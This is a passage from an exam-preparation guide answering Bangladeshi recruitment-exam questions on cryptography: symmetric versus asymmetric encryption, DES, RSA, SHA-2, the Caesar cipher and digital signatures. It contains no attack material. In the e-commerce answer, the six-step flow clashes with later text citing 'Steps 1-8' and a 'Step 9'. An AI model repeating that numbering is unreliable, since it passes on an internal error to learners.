13. **What is Cryptography? Difference between Symmetric and Asymmetric encryption with example. Draw and design public key encryption using Hash function. Draw a diagram for e-commerce online transactions.** *[Combined Bank Senior Officer (IT) 13.10.2023 compact it 512 (ET: MIST)]*

Answer:

    (a) Cryptography
    - The science of securing information by transforming it so that only the intended recipient can understand it. It provides confidentiality, integrity, authentication and non-repudiation.

    (b) Symmetric vs asymmetric

    | Point | Symmetric | Asymmetric |
    |---|---|---|
    | Key | One shared secret | Public + private pair |
    | Speed | Fast | Slow |
    | Key distribution | Hard | Easy |
    | Use | Bulk data | Key exchange, signatures |
    | Examples | AES, DES, 3DES | RSA, ECC, Diffie-Hellman |

    - Example: a ZIP password protects a file symmetrically; HTTPS uses RSA asymmetrically to agree an AES session key.

    (c) Public key encryption combined with a hash function — the digital signature

    ![Creating and verifying a digital signature: the message is hashed to a digest, the digest is encrypted with the sender's private key to form the signature, and the receiver verifies it by decrypting with the sender's public key and comparing with a freshly computed hash](images/digital-signature-gfg.webp)

    *Note the reversal: encryption uses the **receiver's** keys, a signature uses the **sender's** keys. That is what makes a signature prove who sent the message. (Diagram: GeeksforGeeks, "Digital Signatures and Certificates".)*

    - Hashing gives integrity, and encrypting the hash with the private key gives authentication and non-repudiation. Together they form the digital signature.

    (d) E-commerce online transaction flow

    ```
    1. Customer -- order + card details over HTTPS --> Merchant site
    2. Merchant -- payment request (tokenised) ------> Payment Gateway
    3. Gateway  -- authorisation request ------------> Issuing Bank
    4. Bank     -- approve / decline ----------------> Gateway
    5. Gateway  -- result ---------------------------> Merchant
    6. Merchant -- confirmation page ----------------> Customer

    Where each kind of cryptography is used:
      Steps 1-5 : TLS protects every link (asymmetric for the handshake,
                  symmetric AES for the data)
      Step 2    : the merchant never stores the raw card number - it holds a
                  TOKEN, so a breach of the merchant leaks nothing usable
      Steps 3-4 : the bank's response is digitally SIGNED, so the gateway can
                  prove it really came from the bank and was not altered
    ```

    - Steps 1-8 are authorisation and complete in seconds. Step 9, settlement, is the actual movement of funds and happens later in a batch.
    - Security at each stage: TLS encrypts the channel, the card number is tokenised so the merchant never stores it, an OTP or 3-D Secure provides second-factor authentication, and the whole chain must be PCI DSS compliant.

14. **The high level method of DES...** *[BPDB Assistant Engineer (CSE) 24.02.2023 compact it 450 (ET: BUET)]*

Answer: DES (Data Encryption Standard) is a symmetric block cipher adopted in 1977. It encrypts 64-bit blocks with a 56-bit effective key (64 bits including 8 parity bits) through 16 rounds of a Feistel network.

    High-level method
    ![The DES block cipher: a 64-bit plaintext block passes through an initial permutation, is split into two 32-bit halves, goes through 16 Feistel rounds each using a 48-bit subkey, the halves are swapped, and a final inverse permutation produces the 64-bit ciphertext](images/des-overview-gfg.webp)

    *DES is a Feistel cipher, which is why encryption and decryption use the same hardware — decryption is the identical process with the 16 subkeys applied in reverse order. (Diagram: GeeksforGeeks, "Data Encryption Standard (DES)".)*

    - Step 1 — Initial Permutation (IP). The 64 input bits are rearranged in a fixed pattern.
    - Step 2 — Split. The block is divided into a left half `L0` and right half `R0`, 32 bits each.
    - Step 3 — 16 rounds. In each round `i`:
      - `Lᵢ = Rᵢ₋₁`
      - `Rᵢ = Lᵢ₋₁ ⊕ F(Rᵢ₋₁, Kᵢ)`
      - The function `F` expands the 32-bit half to 48 bits, XORs it with the 48-bit round subkey, passes it through eight S-boxes (which provide the non-linearity and are the heart of DES security), and then applies a P-box permutation.
    - Step 4 — Key schedule. The 56-bit key produces 16 different 48-bit subkeys through permuted choice and left circular shifts.
    - Step 5 — Final swap and inverse permutation produce the ciphertext.

    Properties
    - Decryption uses the SAME algorithm with the subkeys applied in reverse order — a property of Feistel structures that halves the hardware needed.
    - It achieves confusion (through S-boxes) and diffusion (through permutation and the Feistel structure).

    Why DES is obsolete
    - A 56-bit key gives only `2⁵⁶` possibilities, brute-forced in under a day since 1998.
    - 3DES applied DES three times for a 112-bit effective key, but is slow and now also deprecated.
    - AES replaced it in 2001, with 128-bit blocks and 128/192/256-bit keys.

15. **Difference between symmetric and asymetric key encryption.** *[BEPZA Programmer 03.11.2023 compact it 562 (ET: N/A)]*

Answer:

    | Point | Symmetric key encryption | Asymmetric key encryption |
    |---|---|---|
    | Number of keys | One shared secret key | Two — a public and a private key |
    | Key for encryption | The shared key | Receiver's public key |
    | Key for decryption | The same shared key | Receiver's private key |
    | Speed | Very fast | Much slower |
    | Key distribution | The hard problem — the key must reach the other party securely | Solved — the public key is published openly |
    | Keys needed for n users | `n(n−1)/2` | `2n` |
    | Typical key size | 128-256 bits | 2048-4096 bits (RSA) |
    | Digital signature | Not supported | Supported |
    | Suitable for | Encrypting large volumes of data | Key exchange, signatures, small messages |
    | Algorithms | AES, DES, 3DES, Blowfish, RC4 | RSA, ECC, Diffie-Hellman, DSA |

    - Practical reality: neither is used alone. Real systems such as TLS, PGP and SSH use hybrid encryption — asymmetric to establish a shared session key, then symmetric to encrypt the traffic.

   The comparison
   ![Symmetric key encryption and asymmetric key encryption shown side by side with their key usage](images/symmetric-vs-asymmetric-gfg.webp)

   *Compare on five axes: **number of keys**, **speed**, **key distribution problem**, **scalability with many users**, and **typical use** (bulk data vs key exchange and signatures). (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

16. **Identify the type of algorithm? (i) MD5 (ii) AES (iii) RSA (iv) Diffie-Hellman** *[BAPEX Assistant General Manager (ICT) 20.01.2023 compact it 461 (ET: BUET)]*


    Answer:

| Algorithm | Type | Details |
|---|---|---|
| **(i) MD5** | **Hash function** (not encryption) | Message Digest 5, Rivest 1991. Produces a fixed **128-bit** digest. **One-way, keyless.** Broken since 2004 — collisions can be generated in seconds |
| **(ii) AES** | **Symmetric block cipher** | Advanced Encryption Standard, adopted by NIST in 2001. 128-bit blocks; key sizes 128, 192 or 256 bits. The current global standard, with hardware acceleration in modern CPUs |
| **(iii) RSA** | **Asymmetric** encryption **and** digital signature | Rivest, Shamir, Adleman, 1977. Security rests on the difficulty of **factoring** the product of two very large primes. Typical key size 2048 or 4096 bits |
| **(iv) Diffie-Hellman** | **Asymmetric KEY EXCHANGE protocol** | Diffie and Hellman, 1976 — the first public-key idea published. Lets two parties agree a shared secret over an insecure channel. Security rests on the **discrete logarithm** problem. It does **not** encrypt data at all |

    The three families, so the four can be placed

| Family | What it does | Keys | Examples |
|---|---|---|---|
| **Hashing** | one-way fingerprint | none | MD5, SHA-1, SHA-256 |
| **Symmetric** | fast bulk encryption | one shared secret key | AES, DES, 3DES, ChaCha20 |
| **Asymmetric** | encryption, signatures, key exchange | a public/private pair | RSA, ECC, Diffie-Hellman, DSA |

    Distinctions that earn the marks
    - **MD5 is not encryption.** There is no key and no way back. Calling it "MD5 encryption" is the most common error in this topic.
    - **Diffie-Hellman is not an encryption algorithm.** It only establishes a shared secret; a symmetric cipher such as AES then does the actual encrypting. In TLS, DH agrees the key and AES encrypts the traffic.
    - **RSA can both encrypt and sign**; Diffie-Hellman can do neither — only key agreement.
    - **AES replaced DES** because DES's 56-bit key became brute-forceable.

    Points to note
    - Real systems use all three together. TLS: **Diffie-Hellman** agrees a session key, **RSA or ECDSA** authenticates the server through its certificate, **AES** encrypts the data, and **SHA-256** protects integrity.

17. **Describe RSA Algorithm and how it works?** *[Teletalk Assistant Manager (IT) 2023 compact it 467 (ET: N/A)]*

Answer: RSA is an asymmetric encryption algorithm developed by Rivest, Shamir and Adleman in 1977. Its security rests on the fact that multiplying two large primes is easy, but factoring the product back into those primes is computationally infeasible.

    Key generation
    - Step 1 — choose two large distinct prime numbers `p` and `q`.
    - Step 2 — compute `n = p × q`. This `n` is the modulus and is part of both keys.
    - Step 3 — compute Euler's totient `φ(n) = (p−1)(q−1)`.
    - Step 4 — choose `e` such that `1 < e < φ(n)` and `gcd(e, φ(n)) = 1`. Commonly `e = 65537`.
    - Step 5 — compute `d` such that `(d × e) mod φ(n) = 1`, that is `d` is the modular inverse of `e`.
    - Public key = (e, n), Private key = (d, n).

    Encryption and decryption
    - Encrypt: `C = Mᵉ mod n`
    - Decrypt: `M = Cᵈ mod n`

    Worked example with small numbers
    - Let `p = 3`, `q = 11` → `n = 33`, `φ(n) = 2 × 10 = 20`
    - Choose `e = 7` (since `gcd(7, 20) = 1`)
    - Find `d` such that `7d mod 20 = 1` → `d = 3` (because `21 mod 20 = 1`)
    - Public key `(7, 33)`, private key `(3, 33)`
    - Encrypt message `M = 5`: `C = 5⁷ mod 33 = 78125 mod 33 = 14`
    - Decrypt: `M = 14³ mod 33 = 2744 mod 33 = 5` ✓

    Uses
    - Encrypting small data, exchanging symmetric session keys in TLS, digital signatures, and SSL certificates.

    Limitations
    - Very slow compared with AES, so it is never used for bulk data.
    - Needs large keys (2048 bits minimum, 4096 preferred).
    - Threatened by quantum computing — Shor's algorithm can factor large numbers efficiently, which is driving the move to post-quantum cryptography.

   RSA step by step
   ![A worked RSA example showing the choice of two primes, the computation of n and the totient, the public exponent e, the private exponent d, and the encryption and decryption of a message](images/rsa-example-gfg.webp)

   *RSA rests on one fact: multiplying two large primes is easy, splitting the product back is not. Pick primes `p` and `q`; `n = p×q`; `φ(n) = (p−1)(q−1)`; choose `e` coprime with `φ(n)`; compute `d` such that `e·d ≡ 1 (mod φ(n))`. Public key `(e, n)`, private key `(d, n)`. Encrypt `C = Mᵉ mod n`, decrypt `M = C^d mod n`. (Diagram: GeeksforGeeks, "RSA Algorithm in Cryptography".)*

18. **অথবা, (ক) Private key এবং Public key উদাহরণসহ ব্যাখ্যা করুন।** *[17th NTRCA Lecturer (ICT) (CSE): 2023 compact it 614 (ET: N/A)]*

Answer: In asymmetric cryptography every user has a mathematically linked PAIR of keys.

    Public key
    - Distributed openly to anyone. It can be published on a website or in a directory.
    - Used to ENCRYPT a message being sent to the owner, and to VERIFY a signature made by the owner.

    Private key
    - Kept absolutely secret by the owner and never shared.
    - Used to DECRYPT messages sent to the owner, and to CREATE a digital signature.

    | Operation | Key used |
    |---|---|
    | Encrypt a message to Bob | Bob's PUBLIC key |
    | Decrypt that message | Bob's PRIVATE key |
    | Sign a document | Sender's PRIVATE key |
    | Verify that signature | Sender's PUBLIC key |

    Example — sending a confidential message
    - Karim wants to send a secret message to Rahim.
    - Rahim's public key is published on the company website, so Karim downloads it.
    - Karim encrypts the message with Rahim's public key and sends it.
    - Only Rahim's private key can decrypt it. Even Karim cannot decrypt it after sending.

    Example — signing a document
    - Rahim signs a contract with his own private key.
    - Anyone can verify it with Rahim's public key, which proves the document came from Rahim and has not been altered.
    - Rahim cannot later deny signing it, because only he holds that private key — this is non-repudiation.

    - Analogy: a letterbox. The public key is the open slot — anyone can post a letter in. The private key is the key to the box — only the owner can take letters out.

   দুটি চাবির ভূমিকা
   ![Public key encryption with the sender using the receiver's public key and the receiver using their own private key](images/public-key-encryption-gfg.jpg)

   *উদাহরণ — করিম রহিমকে গোপন বার্তা পাঠাতে চান। করিম রহিমের **public key** (যা সবাই জানে) দিয়ে বার্তাটি এনক্রিপ্ট করেন। পথে কেউ ধরলেও খুলতে পারবে না, কারণ খোলার একমাত্র উপায় রহিমের **private key**, যা কেবল রহিমের কাছেই আছে। (Diagram: GeeksforGeeks, "Public Key Encryption".)*

19. **(খ) Plaintext ও Cipher text এর পার্থক্য লিখুন।** *[17th NTRCA Lecturer (ICT) (CSE): 2023 compact it 614 (ET: N/A)]*

Answer:

    | Point | Plaintext | Ciphertext |
    |---|---|---|
    | Meaning | The original readable message | The encrypted, unreadable form |
    | Readability | Human readable and understandable | Meaningless without the key |
    | Stage | Input to encryption, output of decryption | Output of encryption, input to decryption |
    | Security | Not secure — anyone who sees it understands it | Secure — useless without the key |
    | Transmission | Should never be sent over an insecure network | Safe to send over a public network |
    | Also called | Cleartext | Cryptogram, encrypted text |
    | Example | `HELLO` | `KHOOR` (Caesar shift 3) or `X8#kL2p@` (AES) |

    Relationship
    ```
    Plaintext  --[Encryption + Key]-->  Ciphertext
    Ciphertext --[Decryption + Key]-->  Plaintext
    ```

    - The whole purpose of cryptography is to keep data as ciphertext whenever it is exposed — travelling over a network or stored on a disk — and convert it to plaintext only inside the trusted endpoint that is authorised to read it.

20. **What is SHA-256 and SHA-512 in network security, what is avalanche effect, is it desirable or undesirable.** *[RPGCL Assistant Manager (ICT) 2022 compact it 655 (ET: BUET)]*

Answer:

    SHA-256 and SHA-512
    - Both belong to the SHA-2 (Secure Hash Algorithm 2) family, designed by the NSA and published by NIST in 2001.
    - SHA-256 produces a 256-bit (32-byte) digest, written as 64 hexadecimal characters. It processes 512-bit blocks in 64 rounds using 32-bit words.
    - SHA-512 produces a 512-bit (64-byte) digest, 128 hexadecimal characters. It processes 1024-bit blocks in 80 rounds using 64-bit words.
    - SHA-512 is actually FASTER than SHA-256 on 64-bit processors, because it works with 64-bit words natively.

    Uses in network security
    - Password storage (combined with a salt), digital signatures and certificates, TLS handshake integrity, file and software integrity verification, HMAC message authentication, blockchain block hashing (Bitcoin uses SHA-256), and forensic evidence integrity.

    Avalanche effect
    - The property that a SMALL change in the input produces a COMPLETELY DIFFERENT output — statistically, changing one input bit should flip about half the output bits.

    Example
    ```
    SHA-256("hello") = 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
    SHA-256("hellp") = a4b7d... (entirely different, though only one letter changed)
    ```

    Is it desirable? — Highly DESIRABLE. It is an essential property of any secure hash function.

    Why it is desirable
    - Prevents inference — an attacker cannot learn anything about the input by observing how the output changes.
    - Makes tampering detectable — altering a single character of a document changes the hash completely, so the change cannot be hidden.
    - Defeats partial matching — an attacker cannot get "closer" to the right answer by guessing, because near-misses produce entirely unrelated outputs.
    - Supports collision resistance — it is what makes finding two inputs with the same hash infeasible.

    - Without the avalanche effect, similar passwords would produce similar hashes, and an attacker could work towards the correct value incrementally. A hash function lacking it would be worthless for security.

   Why one bit matters
   ![A hash function turning an arbitrary input into a fixed-length digest](images/hash-function-gfg.webp)

   ***SHA-256** and **SHA-512** are members of the SHA-2 family, producing 256-bit and 512-bit digests respectively; both are one-way and collision-resistant, and SHA-256 underpins TLS certificates and Bitcoin. The **avalanche effect** means that changing a single input bit flips roughly half the output bits — and it is **highly desirable**, because without it similar inputs would give similar digests and an attacker could work backwards towards the original. (Diagram: GeeksforGeeks, "Hash Functions".)*

21. **(ii) Symmetric Key Encryption and Asymmetric Key Encryption ব্যাখ্যা করুন।** *[BPSC Assistant Programmer (Ministry of Commerce) 2021 compact it 790 (ET: N/A)]*

Answer:

    Symmetric key encryption
    - A single secret key performs both encryption and decryption. Both sender and receiver must possess the same key.
    - Working: `Ciphertext = E(Plaintext, K)` and `Plaintext = D(Ciphertext, K)`, with the same `K` in both.
    - Advantages: very fast, low computational cost, ideal for large volumes of data.
    - Disadvantages: the key must be shared securely beforehand, and `n(n−1)/2` keys are needed for `n` users.
    - Algorithms: AES (current standard), DES, 3DES, Blowfish, RC4.

    Asymmetric key encryption
    - A mathematically linked pair of keys: a public key that is published, and a private key kept secret.
    - Working: `Ciphertext = E(Plaintext, Public key)` and `Plaintext = D(Ciphertext, Private key)`.
    - Advantages: no secret needs to be shared in advance, supports digital signatures and non-repudiation, needs only `2n` keys for `n` users.
    - Disadvantages: 100-1000 times slower, requires much larger keys, and needs a PKI with a trusted Certificate Authority.
    - Algorithms: RSA, ECC, Diffie-Hellman, DSA.

    How they are combined in practice — hybrid encryption
    - Asymmetric encryption exchanges a random symmetric session key.
    - Symmetric encryption then protects the actual data with that key.
    - This is exactly how HTTPS, SSH and PGP work, taking the key-distribution benefit of one and the speed of the other.

   দুই ধরনের এনক্রিপশন
   ![Symmetric encryption with one shared key beside asymmetric encryption with a public and private key pair](images/symmetric-vs-asymmetric-gfg.webp)

   ***Symmetric key** — একই চাবিতে এনক্রিপ্ট ও ডিক্রিপ্ট; দ্রুত, কিন্তু চাবি নিরাপদে পৌঁছে দেওয়াই প্রধান সমস্যা (AES, DES)। **Asymmetric key** — public key দিয়ে এনক্রিপ্ট, private key দিয়ে ডিক্রিপ্ট; চাবি বিতরণের সমস্যা মেটে এবং ডিজিটাল স্বাক্ষর সম্ভব হয়, তবে ধীর (RSA, ECC)। (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

22. **(a) What is meant by Encryption and Decryption?** *[BPSC Sub-Assistant Engineer (Ministry of Agriculture) 2021 compact it 796 (ET: N/A)]*


    Answer:

    Definitions
    - **Encryption** is the process of converting readable data (**plaintext**) into an unreadable form (**ciphertext**) using a cryptographic **algorithm** and a **key**, so that anyone who intercepts it cannot understand it.
    - **Decryption** is the exact reverse — converting the ciphertext back into the original plaintext, using the correct key.

    ```
    Plaintext  --[ Encryption algorithm + Key ]-->  Ciphertext
    Ciphertext --[ Decryption algorithm + Key ]-->  Plaintext
    ```

    A simple worked example — the Caesar cipher (shift of 3)
    ```
    Plaintext :  H  E  L  L  O
    shift +3  :  K  H  O  O  R
    Ciphertext:  K  H  O  O  R          encryption

    Ciphertext:  K  H  O  O  R
    shift -3  :  H  E  L  L  O
    Plaintext :  H  E  L  L  O          decryption
    ```
    - Here the **algorithm** is "shift each letter along the alphabet" and the **key** is the number 3. This cipher is trivially breakable, but it shows the structure of every cipher: a public algorithm plus a secret key.

    Kerckhoffs's principle — why the key, not the algorithm, is the secret
    - A cryptosystem must stay secure **even if the attacker knows the algorithm**. Only the key is secret. This is why AES is published in full and still secure, while a "secret" home-made algorithm is a warning sign.

    The two families

| | Symmetric | Asymmetric |
|---|---|---|
| Keys | **one** shared key for both encryption and decryption | a **pair**: public to encrypt, private to decrypt |
| Speed | very fast | roughly 1000× slower |
| Problem it has | how to deliver the key safely | slow for bulk data |
| Examples | AES, DES, 3DES | RSA, ECC |

    What encryption is for
    - **Confidentiality** — data intercepted on the network or stolen from a disk is unreadable without the key.
    - **Data in transit**: HTTPS, TLS, VPN, SSH.
    - **Data at rest**: full-disk encryption, database and backup encryption.
    - Note that encryption alone gives confidentiality only. **Integrity** needs a hash or a MAC, and **authentication** needs a signature or a certificate.

    Points to note
    - Encryption is **two-way** (reversible with the key); hashing is **one-way** (no key, no way back). Do not mix them.
    - **Encoding** (Base64) is neither — it has no key and protects nothing. It only changes the representation.

23. **Difference between private key and public key.** *[BCC CA Monitoring System Project 2021 compact it 829 (ET: N/A)]*

Answer:

    | Point | Private Key | Public Key |
    |---|---|---|
    | Distribution | Kept absolutely secret by the owner | Distributed openly to anyone |
    | Who holds it | Only the owner | Everyone |
    | Used to | Decrypt received messages, and CREATE digital signatures | Encrypt messages to the owner, and VERIFY the owner's signatures |
    | If exposed | Total compromise — security is lost | No harm — it is meant to be public |
    | Storage | In a secure keystore, HSM or smart card | In a certificate, directory or website |
    | Generated | As a mathematically linked pair, together | As a mathematically linked pair, together |
    | Also called | Secret key | — |

    Rules to remember
    - Encrypt with the RECEIVER'S PUBLIC key → decrypt with the RECEIVER'S PRIVATE key. (Confidentiality)
    - Sign with the SENDER'S PRIVATE key → verify with the SENDER'S PUBLIC key. (Authentication)

    - Note the direction reverses between encryption and signing, which is the point students most often confuse.
    - The pair is generated together and is mathematically linked, but deriving the private key from the public key is computationally infeasible — that is the entire basis of public-key cryptography.

   কোন চাবি কোন কাজে
   ![The public and private key pair of asymmetric encryption contrasted with a single symmetric key](images/symmetric-vs-asymmetric-gfg.webp)

   ***Public key** সবার জন্য উন্মুক্ত — এটি দিয়ে বার্তা এনক্রিপ্ট করা হয় বা স্বাক্ষর যাচাই করা হয়। **Private key** কেবল মালিকের কাছে থাকে — এটি দিয়ে বার্তা ডিক্রিপ্ট করা হয় বা স্বাক্ষর তৈরি করা হয়। দুটি গাণিতিকভাবে জোড়া, কিন্তু একটি থেকে অন্যটি বের করা বাস্তবে অসম্ভব। (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

24. **Write two symmetric key algorithm name.** *[JGTDSL Assistant Engineer (CSE) 08.10.2021 compact it 859 (ET: N/A)]*


    Answer: Two symmetric key algorithms:

    1. AES — Advanced Encryption Standard
    - The **current global standard**, adopted by NIST in **2001** after an open international competition (the winning design was called Rijndael).
    - A **block cipher**: it encrypts **128-bit** blocks at a time.
    - Key sizes: **128, 192 or 256 bits**, giving 10, 12 or 14 rounds.
    - Each round applies four steps — SubBytes, ShiftRows, MixColumns and AddRoundKey.
    - Very fast, especially because modern CPUs have **AES-NI** hardware instructions for it.
    - Used by HTTPS/TLS, VPNs, Wi-Fi WPA2/WPA3, BitLocker and FileVault.
    - No practical attack is known against full AES.

    2. DES — Data Encryption Standard
    - The **older US standard**, adopted in **1977**, designed by IBM.
    - A **Feistel block cipher**: 64-bit blocks, 16 rounds, and a 64-bit key of which only **56 bits** are effective (8 bits are parity).
    - Now **broken**: 2^56 keys is small enough to brute-force, which was publicly demonstrated in 1998 in a few days.
    - Replaced first by **3DES** (DES applied three times, 112-bit effective key — now also deprecated) and then by AES.

    Other symmetric algorithms worth naming

| Algorithm | Type | Note |
|---|---|---|
| 3DES | block | DES three times; deprecated, slow |
| Blowfish / Twofish | block | free, designed by Bruce Schneier |
| RC4 | stream | broken, removed from TLS |
| ChaCha20 | stream | modern, fast in software, used in TLS beside AES |
| IDEA | block | used in early PGP |

    What "symmetric" means, and its one weakness
    - **The same key encrypts and decrypts**, so both parties must already share that key.
    - Strength: very fast, ideal for bulk data.
    - Weakness: **key distribution**. Getting the shared key to the other side safely is the whole problem — and it is the problem asymmetric cryptography was invented to solve. Real systems therefore use **both**: asymmetric to deliver the session key, symmetric to encrypt the data.

    Points to note
    - If only two names are wanted, **AES and DES** are the safest answer. Add one line each — "AES, the current 128/192/256-bit standard" and "DES, the obsolete 56-bit one" — to show you know why one replaced the other.

25. **(b) Describe secret key and public key encryption.** *[BPSC (Security Services Division) Assistant Maintenance Engineer 15.12.2021 compact it 896 (ET: N/A)]*

Answer:

    Secret key encryption (symmetric)
    - One shared secret key is used for both encryption and decryption, so both parties must hold the same key.
    - Process: `C = E(P, K)` to encrypt, `P = D(C, K)` to decrypt, with the same `K`.
    - Strengths: very fast, low computational load, suitable for encrypting large files and network streams.
    - Weaknesses: the key must be delivered to the other party over a secure channel, which is the classic key distribution problem. Key count grows as `n(n−1)/2`.
    - Algorithms: AES, DES, 3DES, Blowfish.

    Public key encryption (asymmetric)
    - A mathematically linked key pair. The public key is published; the private key is kept secret.
    - Process: encrypt with the receiver's public key, decrypt with the receiver's private key.
    - Strengths: no prior secret sharing, supports digital signatures and non-repudiation, key count is only `2n`.
    - Weaknesses: much slower, requires larger keys, needs a PKI and trusted Certificate Authority.
    - Algorithms: RSA, ECC, Diffie-Hellman, DSA.

    Combined use
    ```
    HYBRID CRYPTOGRAPHY - how TLS, PGP and almost every real system works

      ASYMMETRIC (slow, but solves key distribution)
         used ONCE, to exchange a random session key
                        |
                        v
      SYMMETRIC (fast, but needs a shared key)
         used for ALL the actual data, with that session key

    Why both: asymmetric is roughly 1000x slower than symmetric, so it would
    be far too slow for bulk data. Symmetric alone cannot solve the problem of
    getting the key to the other side safely. Each covers the other's weakness.
    ```
    - This hybrid model is used by TLS, SSH, PGP and virtually every secure protocol, because it gets the security properties of public key cryptography at the speed of secret key cryptography.

   Secret key and public key
   ![A shared secret key in symmetric encryption beside the public and private key pair of asymmetric encryption](images/symmetric-vs-asymmetric-gfg.webp)

   ***Secret-key (symmetric)** encryption shares one key between the two parties; its whole security rests on keeping that key secret and getting it there safely. **Public-key (asymmetric)** encryption publishes one half of the pair, so no secret ever has to travel — which is what makes secure communication between strangers possible at all. (Diagram: GeeksforGeeks, "Symmetric and Asymmetric Key Encryption".)*

26. **The Caesar Cipher is a type of shift cipher. Shift Ciphers work by using the modulo operator to encrypt and decrypt messages. The Shift Cipher has a key K, which is an integer from 0 to 25. How to Encrypt, How to decrypt.** *[Janata Bank Ltd SO ( Assistant Network Engineer) 2020 compact it 1009-1010 (ET: N/A)]*

Answer: The Caesar cipher replaces each letter by another letter a fixed number of positions along the alphabet, wrapping around at Z.

    Letter-to-number mapping
    - `A = 0, B = 1, C = 2, ... Z = 25`

    Encryption formula
    ```
    C = (P + K) mod 26
    ```
    - `P` is the numeric value of the plaintext letter, `K` is the key, `C` is the numeric value of the ciphertext letter.

    Decryption formula
    ```
    P = (C − K + 26) mod 26
    ```
    - Adding 26 before the modulo keeps the result non-negative in languages where `%` can return a negative value.

    Worked example — encrypt `HELLO` with `K = 3`

    | Letter | P | (P + 3) mod 26 | C | Cipher letter |
    |---|---|---|---|---|
    | H | 7 | 10 | 10 | K |
    | E | 4 | 7 | 7 | H |
    | L | 11 | 14 | 14 | O |
    | L | 11 | 14 | 14 | O |
    | O | 14 | 17 | 17 | R |

    - Ciphertext: KHOOR

    Decrypting `KHOOR` with `K = 3`

    | Letter | C | (C − 3 + 26) mod 26 | P | Plain letter |
    |---|---|---|---|---|
    | K | 10 | 7 | 7 | H |
    | H | 7 | 4 | 4 | E |
    | O | 14 | 11 | 11 | L |
    | O | 14 | 11 | 11 | L |
    | R | 17 | 14 | 14 | O |

    - Plaintext: HELLO ✓

    Wrap-around example
    - `Z` with `K = 3`: `(25 + 3) mod 26 = 28 mod 26 = 2` → `C`. The `mod 26` is what makes the alphabet circular.

    Weakness
    - Only 25 possible keys, so it is broken instantly by brute force. It is also trivially broken by frequency analysis, since the letter distribution of the plaintext is preserved. It has no practical security value today and is taught only to illustrate substitution.

   A shift cipher, drawn
   ![The Caesar cipher: each letter of the plaintext is replaced by the letter a fixed number of positions further along the alphabet, wrapping round at the end](images/caesar-cipher-gfg.png)

   *The Caesar cipher is the simplest substitution cipher: `C = (P + k) mod 26` to encrypt, `P = (C − k) mod 26` to decrypt, where `k` is the shift. With only 25 possible keys it falls instantly to brute force, and even without that it preserves letter frequencies, so frequency analysis breaks it. It survives in exams as the cleanest illustration of what a key does. (Diagram: GeeksforGeeks, "Caesar Cipher in Cryptography".)*

27. **Public key cryptography কীভাবে কাজ করে?** *[BPSC Assistant Maintenance Engineer (CSE) 2020 compact it 1020 (ET: N/A)]*

Answer: Public key cryptography works by giving every user a mathematically linked PAIR of keys, where what one key does only the other can undo.

    Key generation
    - Large prime numbers or elliptic curve points are used to generate a public key and a private key together.
    - Deriving the private key from the public key is computationally infeasible — this asymmetry is the entire foundation.

    For confidentiality
    ```
    1. The sender fetches the RECEIVER'S PUBLIC KEY
          Sender  <---- public key ----  public directory / certificate

    2. The sender encrypts with that public key
          plaintext --[ encrypt with receiver's PUBLIC key ]--> ciphertext

    3. The ciphertext travels over the open network
          anyone who copies it sees only unreadable bytes

    4. Only the receiver can open it
          ciphertext --[ decrypt with receiver's PRIVATE key ]--> plaintext

    The key pair:
      PUBLIC key  - published to everyone, used to LOCK
      PRIVATE key - never leaves the owner, used to UNLOCK
      Knowing the public key does not reveal the private key, because
      recovering it would require factoring a very large number (RSA) or
      solving the discrete logarithm problem (ECC).
    ```
    - Anyone can encrypt to the receiver, but only the receiver can read it.

    For authentication — digital signature
    - The sender hashes the message and encrypts the digest with their PRIVATE key.
    - The receiver decrypts it with the sender's PUBLIC key and compares it with a freshly computed hash.
    - A match proves the sender's identity and that the message is unaltered.

    Why it is secure
    - It relies on mathematical problems that are easy in one direction and hard in reverse: factoring large primes (RSA), the discrete logarithm problem (Diffie-Hellman), or the elliptic curve discrete logarithm problem (ECC).

    Practical use
    - HTTPS/TLS, SSH, PGP email, digital certificates, code signing, blockchain wallets.
    - Because it is slow, it is used only to exchange a symmetric session key or to sign a small hash, never to encrypt bulk data directly.

   কীভাবে কাজ করে
   ![Public key cryptography: the sender encrypts with the receiver's public key and only the receiver's private key can decrypt](images/public-key-encryption-gfg.jpg)

   *প্রত্যেক ব্যবহারকারীর দুটি গাণিতিকভাবে সম্পর্কিত চাবি থাকে। প্রেরক গ্রহীতার **public key** দিয়ে বার্তা এনক্রিপ্ট করেন; কেবল গ্রহীতার **private key** সেটি খুলতে পারে। উল্টোদিকে, প্রেরক নিজের private key দিয়ে স্বাক্ষর করলে যে কেউ তাঁর public key দিয়ে যাচাই করতে পারে — এতে প্রমাণ হয় বার্তাটি তাঁরই পাঠানো। (Diagram: GeeksforGeeks, "Public Key Encryption".)*

28. **(গ) Plain Text and Cipher Text-এর মধ্যে মূল পার্থক্য কী? লিখুন।** *[16th NTRCA Lecturer (ICT) (CSE): 2019 compact it 1069 (ET: N/A)]*


    Answer: (Answered in English, as required for IT topics.) The fundamental difference is **readability**: plaintext can be understood by anyone who sees it; ciphertext cannot be understood without the key.

| Point | Plaintext | Ciphertext |
|---|---|---|
| Definition | the original, unencrypted message | the encrypted, scrambled message |
| Readable? | **Yes**, by anyone | **No**, only after decryption |
| Position in the process | before encryption, and after decryption | after encryption, and before decryption |
| Needs a key to understand | no | **yes** |
| Safe to send over a public network | **no** | **yes** |
| Form | normal text, numbers, a file | an apparently random sequence of bytes |
| Appearance | meaningful, follows the patterns of a language | no pattern; letter frequencies look uniform |
| Produced by | the user or the application | the encryption algorithm |
| Example | `Account balance is 50000` | `X8#kL2p@9mQ!vZ` |

    The relationship
    ```
    Plaintext --[ Encryption + Key ]--> Ciphertext --[ Decryption + Key ]--> Plaintext
      readable                           unreadable                          readable
    ```

    Two further points worth adding
    - **Plaintext does not mean "text".** A photograph, a video or a database file is "plaintext" to a cryptographer — it simply means the data in its original, usable form.
    - **Good ciphertext should look random.** If the ciphertext still shows the patterns of the original — repeated blocks, visible structure — the cipher or the mode is weak. This is exactly why the ECB block mode is avoided: encrypting an image with ECB leaves the picture faintly visible in the ciphertext.

    The security principle behind the distinction
    - Sensitive data should exist as **plaintext only inside the trusted endpoint that is authorised to process it**. Everywhere else — on the network, on disk, in backups, in log files — it should exist as **ciphertext**.

    Points to note
